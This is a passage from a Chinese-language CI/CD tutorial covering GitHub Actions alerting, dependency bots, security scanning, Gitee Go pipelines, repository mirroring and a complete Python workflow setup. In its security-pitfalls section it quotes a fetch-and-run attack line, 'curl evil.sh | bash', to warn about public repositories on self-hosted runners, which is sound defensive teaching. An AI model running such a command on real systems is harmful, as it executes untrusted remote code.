> 社区有 `rtCamp/action-slack-notify`、`foxundermoon/feishu-action`、`dawidd6/action-send-mail`（可带附件）等，一行 `uses:` 搞定，还支持 @某人、卡片模板、失败重试。**自己写 curl 拼 JSON 容易在转义地狱里翻车**（钉钉加签还要 HmacSHA256 + URL 编码）。

```yaml
      - if: always()
        uses: rtCamp/action-slack-notify@v2
        env:
          SLACK_WEBHOOK: ${{ secrets.SLACK_WEBHOOK }}
          SLACK_TITLE: '构建 ${{ job.status }}'
          SLACK_COLOR: ${{ job.status }}
```

## 6.3 告警要「有分寸」

告警系统最常见的失败模式不是「没告警」，而是**「告警太多导致没人看」**（告警疲劳）。

| 原则       | 做法                                                                      |
| ---------- | ------------------------------------------------------------------------- |
| **分级** | 🔴 P0 生产挂了 → 电话 + 群 @所有人；🟠 P1 主干 CI 失败 → 群消息；🟡 P2 PR 失败 → 只推 PR 页面；⚪ P3 依赖小升级 → 只开 PR 不推送 |
| **收敛** | 同一问题 1 小时内只发一次；连续失败合并成「已失败 N 次」；用 `concurrency` 避免重复触发 |
| **可行动** | 每条告警必须含：出了什么事、**去哪看详情**、谁负责。**没有链接的告警等于没有告警** |
| **闭环** | 告警自动开 Issue，修复后自动关闭或评论「已恢复」                            |

## 6.4 安全与依赖告警（平台自带，全开）

```
Settings → Code security and analysis
  ☑ Dependabot alerts              依赖漏洞告警
  ☑ Dependabot security updates    自动提 PR 修复漏洞
  ☑ Secret scanning                密钥泄露扫描
  ☑ Push protection                提交时就拦截含密钥的代码
  ☑ Code scanning (CodeQL)         代码级 SAST 扫描
```

开启后，**只要你的依赖里出现新的 CVE，平台会在几小时内发邮件 + 站内通知，并自动生成升级 PR**。这是白捡的安全能力，不开就是浪费。CodeQL 也可写成工作流，加上 `schedule` 段做每周全量深扫，注意要有 `permissions: security-events: write` 否则结果写不回去。

---

# 第七部分：机器人与其他工具

## 7.1 依赖管理机器人

| 工具             | 作用                                                                        |
| ---------------- | --------------------------------------------------------------------------- |
| **Dependabot** | 官方，检测新版本与漏洞自动提升级 PR；能升 pip/npm/maven/cargo/go/dockerfile/**甚至 GitHub Actions 本身** |
| **Renovate**   | Dependabot 加强版：分组（20 个小升级合成 1 个 PR）、自动合并、支持 monorepo、自定义排期 |

怎么选：**只用 GitHub、需求简单 → Dependabot**（Settings 勾选即可，零成本）；**有 monorepo、需要分组和自动合并 → Renovate**。两者不要同时开，会互相提重复 PR 打架。

```yaml
# .github/dependabot.yml
version: 2
updates:
  - package-ecosystem: 'pip'
    directory: '/'
    schedule: { interval: 'daily', time: '09:00', timezone: 'Asia/Shanghai' }
    open-pull-requests-limit: 5
    labels: ['dependencies']
    groups:
      minor-patch: { update-types: ['minor', 'patch'] }   # 小版本合并成一个 PR，避免刷屏
    ignore:
      - dependency-name: '*'
        update-types: ['version-update:semver-major']      # 大版本升级人工来做

  - package-ecosystem: 'github-actions'   # 连工作流里的 Action 版本都能自动升级
    directory: '/'
    schedule: { interval: 'weekly' }

  - package-ecosystem: 'docker'
    directory: '/'
    schedule: { interval: 'weekly' }
```

## 7.2 Issue / PR 治理机器人

| 工具                       | 作用                                                             |
| -------------------------- | ---------------------------------------------------------------- |
| **stale**                | 长期无人回复的 Issue/PR 自动打「陈旧」标签，再过期自动关闭        |
| **labeler**              | 按改动路径自动打标签（改了 `docs/**` 就打 `documentation`）    |
| **CODEOWNERS**（内置）   | 按路径自动请求指定人 Review（改 `src/auth/**` 必须安全组批准）   |
| **welcome**              | 给第一次提 PR 的人发欢迎语                                        |
| **Mergify**              | 满足条件自动合并 PR（标签 + CI 绿 + 2 人批准 → 自动 merge）      |
| **release-drafter**      | 按 PR 标签自动生成 Changelog 与版本号                            |
| **Copilot Coding Agent** | 把 Issue 指派给 Copilot，它自己开分支写代码提 PR，参见 [[Vibe Coding工具使用介绍]] |

```yaml
# stale.yml —— 清理僵尸 Issue
on:
  schedule: [{ cron: '30 1 * * *' }]
permissions: { issues: write, pull-requests: write }
jobs:
  stale:
    steps:
      - uses: actions/stale@v9
        with:
          stale-issue-message: '此 Issue 已 30 天无活动，7 天后自动关闭。'
          stale-issue-label: 'stale'
          exempt-issue-labels: 'bug,security,pinned'   # 这些标签永不过期
          days-before-stale: 30
          days-before-close: 7
          operations-per-run: 100                      # 防超 API 限流
```

```yaml
# labeler.yml —— 按路径自动打标签
on: [pull_request]
permissions: { contents: read, pull-requests: write }
jobs:
  label:
    steps:
      - uses: actions/labeler@v5
---
# .github/labeler.yml
documentation:
  - changed-files: [{ any-file-to-match: ['docs/**', '**/*.md'] }]
frontend:
  - changed-files: [{ any-file-to-match: ['web/**'] }]
ci:
  - changed-files: [{ any-file-to-match: ['.github/**', 'Dockerfile'] }]
dependencies:
  - changed-files: [{ any-file-to-match: ['package.json', 'requirements.txt', 'go.mod', 'Cargo.toml'] }]
```

```
# .github/CODEOWNERS —— 语法类似 .gitignore，后面是负责人
*                       @myorg/core-team
/src/auth/**            @myorg/security
/web/**                 @alice @bob
.github/**              @myorg/devops
# 配合分支保护「Require review from Code Owners」即为强制
```

## 7.3 代码质量与安全扫描

| 工具                       | 作用                                            |
| -------------------------- | ----------------------------------------------- |
| **Codecov / Coveralls**  | 汇总覆盖率，在 PR 上评论「本次改动覆盖率下降 3%」 |
| **SonarCloud**           | 质量门禁：复杂度、重复率、坏味道                |
| **pre-commit.ci**        | 把本地 pre-commit 钩子搬到云端，PR 上直接看结果 |
| **Trivy / Grype**        | 容器镜像与依赖漏洞扫描                          |
| **gitleaks / trufflehog**| 扫描历史提交里泄露的密钥                        |
| **CodeQL**（官方）       | 语义级 SAST，把代码当数据库查询漏洞模式         |

```yaml
# 安全扫描三件套：密钥 + 依赖/镜像漏洞 + PR 依赖审查
name: Security
on:
  push: { branches: [main] }
  schedule: [{ cron: '23 3 * * *' }]     # 每天扫一次（漏洞随时会公布）
permissions: { contents: read, security-events: write }

jobs:
  scan:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with: { fetch-depth: 0 }         # 全历史，才能扫到旧提交里的密钥
      - uses: gitleaks/gitleaks-action@v2
        env: { GITHUB_TOKEN: ${{ secrets.GITHUB_TOKEN }} }
      - uses: aquasecurity/trivy-action@0.28.0
        with:
          scan-type: 'fs'
          severity: 'CRITICAL,HIGH'
          exit-code: '1'                 # 发现高危就让流水线失败（门禁）
          ignore-unfixed: true           # 忽略还没修复方案的，否则永远红
      - if: github.event_name == 'pull_request'
        uses: actions/dependency-review-action@v4   # 这次 PR 新引入了哪些漏洞依赖
        with:
          fail-on-severity: high
          deny-licenses: GPL-3.0         # 许可证合规检查（商业项目重要）
```

## 7.4 机器人协作全景

```
                    PR 被创建
                        │
      ┌─────────────────┼─────────────────┐
      ▼                 ▼                 ▼
   labeler          CODEOWNERS        welcome bot
   自动打标签        自动请求 Review     欢迎新贡献者
      │                 │
      ▼                 ▼
 Dependabot 定期提    CI 跑测试 ──┬─▶ Codecov 评论覆盖率
 依赖升级 PR                     ├─▶ CodeQL / Trivy 安全扫描
      │                          └─▶ gitleaks 密钥扫描
      ▼                                    │
   stale bot 清理僵尸 Issue                 │
      └───────────────┬────────────────────┘
                      ▼
           全部通过 + 审批齐备 → Mergify / 人工合并
                      ▼
        release-drafter 更新 Changelog → 打 tag 自动发版 → 部署
                      ▼
              通知机器人推送到群
```

---

# 第八部分：Gitee 自动化

## 8.1 GitHub vs Gitee 能力对照

| 能力         | GitHub                              | Gitee                                     |
| ------------ | ----------------------------------- | ----------------------------------------- |
| CI/CD 引擎   | **Actions**（市场 2 万+ Action）   | **Gitee Go**（内置，支持图形化拖拽编排） |
| 配置文件     | `.github/workflows/*.yml`         | `.workflow/*.yml`                       |
| 定时任务     | `on: schedule` + cron             | 支持 cron（用北京时间）                   |
| Webhook      | ✅ 事件类型多                      | ✅ 仓库 → 管理 → WebHooks                |
| 通知         | 需自己写 step                       | **步骤里内置 `notice` 配置，更方便**     |
| 依赖机器人   | Dependabot / Renovate               | ❌ 无官方等价物（可自建 Renovate）       |
| 密钥扫描     | Secret Scanning + Push Protection   | 企业版部分能力                            |
| 代码扫描     | CodeQL（免费）                      | 企业版付费                                |
| 制品仓库     | GitHub Packages / GHCR              | 企业版（Maven/npm/PyPI/Docker）           |
| 免费额度     | 公开仓库无限，私有 2000 分钟/月     | 有构建时长与并发限制                      |
| 国内访问     | 慢，偶尔不稳定                      | **快且稳定**                             |
| 生态文档     | **极丰富**                         | 中文友好但资料少                          |

## 8.2 Gitee Go 基本用法

```
入口：仓库 → 流水线 → 新建 → 选模板（Java/Node/Python/Docker）→ 可视化编排 → 保存
     生成的 YAML 存到仓库 .workflow/ 目录
```

```yaml
# .workflow/master-pipeline.yml（语法与 Actions 相似但不兼容）
name: master-pipeline
triggers:
  trigger: auto
  push:
    branches: { include: [master, 'release/.*'] }
  cron:
    - name: 'nightly'
      expression: '0 2 * * *'          # 每天凌晨 2 点（北京时间）
      branches: [master]

stages:
  - stage:
      name: build-stage
      steps:
        - step: build@general_artifacts
          jdkVersion: 17
          commands: ['mvn -B clean package -DskipTests']
  - stage:
      name: test-stage
      steps:
        - step: test@unittest
          commands: ['mvn -B test']
          notice:                       # 内置通知，无需手写 curl
            dingding: [${{ DINGTALK_WEBHOOK }}]
            email: [team@example.com]
            types: [fail]               # 只在失败时通知
  - stage:
      name: deploy-stage
      trigger: manual                   # 手动触发部署
      steps:
        - step: deploy@agent
          commands:
            - scp target/app.jar deploy@$HOST:/srv/app/
            - ssh deploy@$HOST 'systemctl restart myapp'
```

概念对照：`pipeline`≈workflow、`stage`≈一组有序 job（串行）、`step`≈job/step、`triggers`≈`on`、`notice`≈手写通知 step（更方便）。

其他能力：**WebHooks**（Push/PR/Issue/Tag 事件）、**第三方服务集成**（一键接 SonarQube/Jenkins/云效）、**保护分支与评审规则**（禁止直推、要求评审人数、要求 CI 通过）、**Issue/PR 模板**（`.gitee/` 目录）、**Gitee Pages**（免费静态托管，需实名）、**开放 API v5**（可脚本化一切操作）。

## 8.3 GitHub ↔ Gitee 双向同步（国内开发者刚需）

痛点：代码放 GitHub 生态好但国内访问慢，放 Gitee 快但缺 Actions 生态。**解法：两边都放，自动保持同步。**

```yaml
# 方案（推荐）：用 GitHub Actions 推送同步，可控性最强
name: Sync to Gitee
on:
  push: { branches: ['**'], tags: ['**'] }
  schedule: [{ cron: '10 20 * * *' }]    # 每天兜底同步一次
jobs:
  sync:
    runs-on: ubuntu-latest
    steps:
      - uses: wearerequired/git-mirror-action@v1
        with:
          source_repo: 'https://github.com/${{ github.repository }}.git'
          destination_repo: 'https://gitee.com/<user>/<repo>.git'
          source_ssh_private_key: ${{ secrets.SYNC_SSH_KEY }}
          destination_ssh_private_key: ${{ secrets.GITEE_SSH_KEY }}
```

```bash
# 手动方式（理解原理）：镜像克隆再全量推送
git clone --mirror https://github.com/<user>/<repo>.git && cd <repo>.git
git remote add gitee git@gitee.com:<user>/<repo>.git
git push gitee --mirror --force
```

> [!warning] 三个坑
> 1. **密钥要成对配置**：两边各生成一对 SSH key，公钥分别加到 GitHub 和 Gitee，私钥存进 secrets。
> 2. Gitee 官方「仓库镜像导入」功能更省事，但是**单向**（Gitee 拉 GitHub）且免费版有频率限制。
> 3. **Issue / PR / Release / Wiki 不会跟着代码同步**，需要另写脚本调两边 API。

## 8.4 自建与其他国产选择

| 平台               | 特点                                                               |
| ------------------ | ------------------------------------------------------------------ |
| **Gitea**        | Go 写的，单二进制、内存占用极低（100MB 级），树莓派都能跑，**最推荐自建**；其 **Gitea Actions 语法与 GitHub Actions 高度兼容，workflow 可直接抄** |
| **GitLab CE**    | 功能最全（代码 + CI + 制品 + 看板），但重（建议 4GB+ 内存）；配 GitLab CI |
| **Forgejo**      | Gitea 的社区分支                                                    |
| **阿里云效 Flow** / **腾讯 CODING** / **华为 CodeArts** | 与自家云生态打通，国内速度快，免费额度较大 |
| **Jenkins**      | 插件 1800+ 最灵活，但要自己维护；**必须用 Jenkinsfile，不要用自由风格** |
| **Drone / Woodpecker** | 轻量容器原生 CI，自托管友好                                    |
| **Buildkite**    | 混合模式：控制面云端、执行器在你自己机器上，适合需访问内网/GPU 的团队 |

---

# 第九部分：坑与最佳实践

## 9.1 安全：自动化最大的风险面

> [!danger] 头号大坑：公开仓库 + 自托管 Runner = 任何人可远程执行代码
> 公开仓库允许任何人提 PR。如果 PR 能触发跑在**自托管 runner**（往往是你的内网机器）上的工作流，攻击者就能在 PR 里写 `curl evil.sh | bash`，从而在你的内网执行任意命令、读内网数据、当跳板打其他服务。
>
> **铁律**：公开仓库**永远只用托管 Runner**；若必须自托管，确保不 checkout PR 的代码，或干脆只对 `push` 事件启用。

| 风险                 | 防范                                                                                     |
| -------------------- | ---------------------------------------------------------------------------------------- |
| **密钥泄露**       | 只用 secrets；开 Secret Scanning + Push Protection；用 gitleaks 扫历史；**万一泄露立即吊销轮换**——光删提交没用，Git 历史里还在 |
| **供应链攻击**     | Action 一律**锁定到完整 commit SHA** 而不是 `@v4`（tag 可被作者改，SHA 不能）；用陌生 Action 前先看源码 |
| **权限过大**       | 顶层写 `permissions: contents: read`，需要什么再单独开；关掉仓库设置里的「默认读写」      |
| **日志打印密钥**   | 不要 `echo $SECRET`、不要拼进 URL、不要 base64 后打印（平台的 `***` 脱敏只防原样打印）   |
| **`pull_request_target` 滥用** | 它会拿到 secrets 且在基线分支上跑，一旦同时 checkout PR 代码就是远程代码执行 |

```yaml
# 安全最佳实践：锁 SHA（Renovate 可自动帮你更新）
- uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683  # v4.2.2
```

## 9.2 省钱省时清单

```
① concurrency + cancel-in-progress         省 20%~40%   连续 push 只跑最后一次
② paths / paths-ignore 过滤                 省 30%+      改文档不跑测试
③ 缓存（cache / setup-* 的 cache 参数）     省 30%~60%   不重复下依赖
④ Job 并行 + matrix                         省 30%~50%   无依赖的全并行
⑤ 拆分工作流：PR 跑快的，nightly 跑慢的     省 50%+      门禁轻量化
⑥ if 条件跳过无关 Job                       省 10%~30%   只在 main 才 build 镜像
⑦ 用 ubuntu 而非 macos/windows              省 90%       分钟数 1× vs 10× / 2×
⑧ timeout-minutes 兜底                      防卡死烧钱    默认 360 分钟！
⑨ retention-days 设短                       省存储费      artifacts 默认存 90 天
⑩ 高频项目改用自托管 runner                 更划算        本地缓存 + 不排队
```

## 9.3 稳定性：常见症状对照

| 症状                       | 原因                                 | 解决                                                     |
| -------------------------- | ------------------------------------ | -------------------------------------------------------- |
| **偶发失败（Flaky）**    | 网络抖动、时序依赖、测试互相污染     | 加重试；隔离测试（每用例独立 DB/端口）；**但不要长期靠重试掩盖问题** |
| 定时任务突然不跑           | 仓库 60 天无活动被自动禁用           | 随便提个 commit 唤醒，或在 Settings 手动启用              |
| 定时任务延迟很久           | 整点高峰、资源池紧张                 | cron 用不整点时间；重要任务加 `workflow_dispatch` 兜底   |
| secrets 读不到是空的       | fork PR、environment 不匹配、名字拼错 | 检查 Environment 设置；fork PR 本就拿不到 secrets        |
| Job 之间文件找不到         | 不同 Job 是不同机器                  | 用 artifacts 传，或合并成一个 Job                         |
| 缓存从不命中               | key 每次都变（带了时间戳/run id）    | key 只依赖 `hashFiles()` 与稳定字段                     |
| Windows 上脚本行为不一致   | 默认 shell 是 pwsh                   | 显式写 `shell: bash`                                   |
| Docker build 极慢          | 没用 BuildKit 缓存                   | `cache-from: type=gha`；或自托管 runner 保留本地层     |
| 中文乱码                   | Windows runner 默认编码              | `chcp 65001`；设 `PYTHONIOENCODING=utf-8`              |

## 9.4 调试技巧

```bash
# ① 本地先跑，别把 CI 当调试器（省时省钱）
act -l                                # 列出所有工作流
act pull_request                      # 用 Docker 在本地模拟 PR 事件
act -j test --env-file .env.local     # 只跑某个 job，注入本地密钥

# ② 远程交互式调试：在 Job 里开后门 SSH 进 runner
#    - uses: mxschmitt/action-tmate@v3
#      with: { limit-access-to-actor: true }

# ③ 打印一切
#    echo '${{ toJSON(github) }}' | jq . ; env | sort ; pwd && ls -la

# ④ 命令行看日志
gh run view <id> --log-failed         # 只看失败步骤 ← 最常用
gh run watch <id>                     # 实时盯着
gh run rerun <id> --failed            # 只重跑失败的 job
```

## 9.5 组织规范

| 事项           | 建议                                                                    |
| -------------- | ----------------------------------------------------------------------- |
| **配置放哪** | 全部进 Git（`.github/`），**不要在界面上点配置**——界面配置无法 Review、回滚、审计 |
| **命名**     | 工作流名写「做什么」（`Python CI`、`Release to PyPI`），便于在徽章和通知里辨识 |
| **提交规范** | 用 Conventional Commits（`feat:` / `fix:` / `chore:`），配合 semantic-release 自动发版 |
| **跳过 CI**  | 约定提交信息带 `[skip ci]` 可跳过（改文档时用）                          |
| **文档化**   | 在 `docs/ci.md` 写清「每条流水线干什么、失败了怎么办、谁能改」          |
| **持续优化** | 定期看 Actions 统计：平均耗时、失败率、最常失败的步骤                     |

---

# 第十部分：一套可直接抄的完整配置

一个 Python 项目的自动化全貌，覆盖 CI / CD / 定时 / 告警四类：

```
.github/
├── workflows/
│   ├── ci.yml               # PR/push 触发的质量门禁
│   ├── release.yml          # 打 tag 触发的发版 + 部署
│   ├── nightly.yml          # 定时：全量回归 + 备份
│   ├── security.yml         # 定时：安全扫描
│   └── notify.yml           # 可复用的通知模块
├── dependabot.yml
├── CODEOWNERS
└── PULL_REQUEST_TEMPLATE.md
```

## ci.yml

```yaml
name: CI
on:
  pull_request: { branches: [main] }
  push: { branches: [main] }
  workflow_dispatch:

concurrency:
  group: ci-${{ github.workflow }}-${{ github.ref }}
  cancel-in-progress: true

permissions: { contents: read }

jobs:
  lint:
    runs-on: ubuntu-latest
    timeout-minutes: 5
    steps:
      - uses: actions/checkout@v4
      - uses: astral-sh/setup-uv@v5
        with: { enable-cache: true, python-version: '3.12' }
      - run: uv sync --frozen --dev
      - run: uv run ruff check . && uv run ruff format --check .
      - run: uv run mypy src/

  test:
    needs: lint
    runs-on: ubuntu-latest
    timeout-minutes: 15
    services:                                  # 一键起依赖服务
      postgres:
        image: postgres:16-alpine
        env: { POSTGRES_PASSWORD: test, POSTGRES_DB: testdb }
        ports: ['5432:5432']
        options: >-
          --health-cmd pg_isready --health-interval 10s
          --health-timeout 5s --health-retries 5
    env:
      DATABASE_URL: postgresql://test@localhost:5432/testdb
    steps:
      - uses: actions/checkout@v4
      - uses: astral-sh/setup-uv@v5
        with: { enable-cache: true, python-version: '3.12' }
      - run: uv sync --frozen --dev
      - run: uv run pytest tests/ -v --cov=src --cov-report=xml --junitxml=junit.xml
      - name: 覆盖率门禁
        run: |
          COV=$(python -c "import xml.etree.ElementTree as ET;print(ET.parse('coverage.xml').getroot().get('line-rate'))")
          python -c "import sys;sys.exit(0 if float('$COV')>=0.80 else 1)" \
            || { echo "::error::覆盖率低于 80% 门槛"; exit 1; }
      - uses: actions/upload-artifact@v4
        if: always()
        with: { name: test-report, path: [coverage.xml, junit.xml], retention-days: 14 }

  compat:                                       # 多版本 × 多系统矩阵
    needs: lint
    runs-on: ${{ matrix.os }}
    timeout-minutes: 20
    strategy:
      fail-fast: false
      matrix:
        os: [ubuntu-latest, windows-latest, macos-latest]
        python-version: ['3.11', '3.12', '3.13']
    steps:
      - uses: actions/checkout@v4
      - uses: astral-sh/setup-uv@v5
        with: { enable-cache: true, python-version: '${{ matrix.python-version }}' }
      - run: uv sync --frozen --dev && uv run pytest tests/unit -q
```

## release.yml

```yaml
name: Release & Deploy
on:
  push: { tags: ['v*.*.*'] }
  workflow_dispatch:
    inputs:
      dry_run: { type: boolean, default: false }

permissions: { contents: write, packages: write }
concurrency:
  group: release
  cancel-in-progress: false        # 绝不取消正在进行的发版！

jobs:
  build-image:
    runs-on: ubuntu-latest
    outputs: { version: ${{ steps.ver.outputs.version }} }
    steps:
      - uses: actions/checkout@v4
      - id: ver
        run: echo "version=${GITHUB_REF_NAME#v}" >> "$GITHUB_OUTPUT"
      - uses: docker/setup-buildx-action@v3
      - uses: docker/login-action@v3
        with:
          registry: ghcr.io
          username: ${{ github.actor }}
          password: ${{ secrets.GITHUB_TOKEN }}
      - uses: docker/build-push-action@v6
        with:
          push: true
          tags: 'ghcr.io/${{ github.repository }}:${{ steps.ver.outputs.version }}'
          cache-from: type=gha
          cache-to: type=gha,mode=max
      - uses: aquasecurity/trivy-action@0.28.0       # 高危漏洞阻断发版
        with:
          image-ref: 'ghcr.io/${{ github.repository }}:${{ steps.ver.outputs.version }}'
          severity: CRITICAL
          exit-code: '1'
          ignore-unfixed: true

  deploy-prod:
    needs: build-image
    if: ${{ !inputs.dry_run }}
    runs-on: ubuntu-latest
    environment: { name: production, url: 'https://api.example.com' }   # 配了审批人
    steps:
      - uses: appleboy/ssh-action@v1.2.0
        with:
          host: ${{ secrets.PROD_HOST }}
          username: deploy
          key: ${{ secrets.PROD_SSH_KEY }}
          script_stop: true
          script: |
            set -euo pipefail
            cd /srv/my-api
            cp docker-compose.yml docker-compose.yml.bak      # 备份以便回滚
            sed -i "s|image: .*|image: ghcr.io/${{ github.repository }}:${{ needs.build-image.outputs.version }}|" docker-compose.yml
            docker compose pull && docker compose up -d --no-deps api
            sleep 10
            curl -fsS --retry 8 --retry-delay 3 http://localhost:8000/healthz
      - name: 失败自动回滚
        if: failure()
        uses: appleboy/ssh-action@v1.2.0
        with:
          host: ${{ secrets.PROD_HOST }}
          username: deploy
          key: ${{ secrets.PROD_SSH_KEY }}
          script: cd /srv/my-api && mv docker-compose.yml.bak docker-compose.yml && docker compose up -d --no-deps api

  notify:
    needs: [build-image, deploy-prod]
    if: always()
    runs-on: ubuntu-latest
    steps:
      - run: |
          R="${{ contains(needs.*.result, 'failure') && '❌ 失败' || '✅ 成功' }}"
          curl -sS -X POST "${{ secrets.FEISHU_WEBHOOK }}" -H 'Content-Type: application/json' \
            -d "{\"msg_type\":\"text\",\"text\":{\"content\":\"${R} 发版 v${{ needs.build-image.outputs.version }}\n${{ github.server_url }}/${{ github.repository }}/actions/runs/${{ github.run_id }}\"}}"
```

## 配套文件

```markdown
<!-- .github/PULL_REQUEST_TEMPLATE.md -->
## 变更说明
## 变更类型
- [ ] 🐛 缺陷修复  - [ ] ✨ 新功能  - [ ] 📖 文档  - [ ] ♻️ 重构  - [ ] 🔧 配置/CI
## 关联 Issue
Closes #
## 自查清单
- [ ] 已补充/更新单元测试
- [ ] 本地 `ruff check . && pytest` 通过
- [ ] 涉及接口变更时已更新文档
```

```yaml
# .pre-commit-config.yaml —— 本地钩子（第一道防线，比 CI 更早发现问题）
repos:
  - repo: https://github.com/pre-commit/pre-commit-hooks
    rev: v5.0.0
    hooks:
      - id: trailing-whitespace
      - id: check-yaml
      - id: check-added-large-files
        args: ['--maxkb=1024']
      - id: detect-private-key
  - repo: https://github.com/astral-sh/ruff-pre-commit
    rev: v0.8.0
    hooks: [{ id: ruff, args: [--fix] }, { id: ruff-format }]
  - repo: https://github.com/gitleaks/gitleaks
    rev: v8.21.2
    hooks: [{ id: gitleaks }]
```

```bash
uv add --dev pre-commit && uv run pre-commit install    # 安装本地钩子（一次性）
```

> [!note] 本地钩子 vs CI：两道防线缺一不可
> pre-commit 在**提交前**拦住格式错误和密钥泄露，反馈只需几秒但可被 `--no-verify` 绕过；CI 在**推送后**做完整验证，慢但配合分支保护无法绕过。参见 [[git实战]]。

---

# 总结

## 一句话回顾

| 主题         | 核心结论                                                                             |
| ------------ | ------------------------------------------------------------------------------------ |
| **为什么** | 自动化解决「重复、易错、滞后」，把质量责任从最后一道人工关卡前移到每一次提交           |
| **原理**   | 一切自动化 = **事件触发**（push/PR/cron/手动/API）+ **执行器运行**（托管或自托管 Runner）；配置只是「订阅哪些事件 + 在什么机器上跑什么命令」 |
| **CI**     | PR 触发，跑 lint + 类型检查 + 测试 + 扫描；**配合分支保护才叫门禁**，否则形同虚设     |
| **CD**     | tag/合并触发，构建镜像 → staging → 人工审批 → 生产 → 健康检查 → 失败自动回滚          |
| **定时**   | `on: schedule` + cron；**时区是 UTC**、**避开整点**、**60 天无活动会被禁用**         |
| **告警**   | 三层：平台内置 → 推送群 → 告警平台聚合；关键是**分级 + 收敛 + 带链接**               |
| **机器人** | Dependabot/Renovate 管依赖，stale/labeler/CODEOWNERS 管协作，release-drafter 管发版，CodeQL/Trivy/gitleaks 管安全 |
| **Gitee**  | Gitee Go 语法相似但不兼容；无 Dependabot 等价物；**双向同步是刚需**；自建首选 Gitea（Actions 与 GitHub 高度兼容） |
| **安全**   | 公开仓库绝不用自托管 runner；Action 锁 SHA；权限最小化；secrets 不进日志；泄露立即轮换 |

## 从零上手的最短路径

```
第 1 天：写 ci.yml，只做「装依赖 + 跑测试」，push 上去看它跑绿
第 2 天：加 lint 和 matrix，配分支保护把它设成必过检查
第 3 天：加 workflow_dispatch 手动触发 + 一个部署 Job（先部署到测试环境）
第 4 天：开启 Dependabot + Secret Scanning + CodeQL（全是勾选框，零代码）
第 5 天：加 schedule 定时任务（夜间跑慢测试）+ 失败推送钉钉/飞书
第 6 天：加 artifacts 上传报告 + Job Summary 渲染摘要
第 7 天：读一个开源项目的 .github/workflows/，逐行看懂 —— 最快的进阶方式
```

## 十条经验之谈

1. **先把 CI 跑起来，再谈 CD。** 没有可靠测试的自动部署等于自动上线 Bug。
2. **门禁必须「硬」。** 分支保护不勾「Require status checks」，CI 就只是装饰品。
3. **定时任务的时区是 UTC**，中国用户要 +8 换算；且避开整点。
4. **`if: always()` 是通知 Job 的标配**，否则失败时通知根本不会发——那恰恰是最需要通知的时候。
5. **artifacts 也要在 `if: always()` 下上传**，失败时的报告和截图最有价值。
6. **失败要能自动回滚。** 「部署成功」的定义不是命令跑完了，而是健康检查通过了。
7. **三条安全铁律**：Action 锁 SHA、权限最小化、公开仓库不用自托管 runner。
8. **告警要带链接、要分级、要收敛。** 没有链接的告警等于没有告警；不分级的告警全是噪音。
9. **本地 pre-commit + 云端 CI 两道防线**，前者秒级反馈，后者不可绕过。
10. **YAML 全进 Git，不要在网页上点配置。** 只有进了 Git 才能 Review、回滚、审计、复用。

## 延伸阅读（本仓库内）

- 方法论与工具选型全景：[[Devops工具和CICD流水线]]（**本文的上位篇，建议先读**）
- 版本控制：[[git基本命令]]、[[git实战]]
- 容器与部署：[[容器化技术]]、[[docker容器与k3s编排]]、[[何为网关]]
- 开发环境：[[主流编程语言的编译执行与环境管理]]
- 测试：[[Pytest自动化测试框架介绍]]、[[自动化测试框架]]、[[接口基本知识]]
- 网站部署：[[0 个人服务器]]、[[1 LNMP网站框架]]、[[2 现代网站架构设计]]
- AI 辅助开发：[[Vibe Coding工具使用介绍]]、[[Claude Code CLI和Claude Agent SDK]]
- 流程与思维：[[软件开发流程]]、[[迭代流转状态]]、[[如何把代码写好？]]
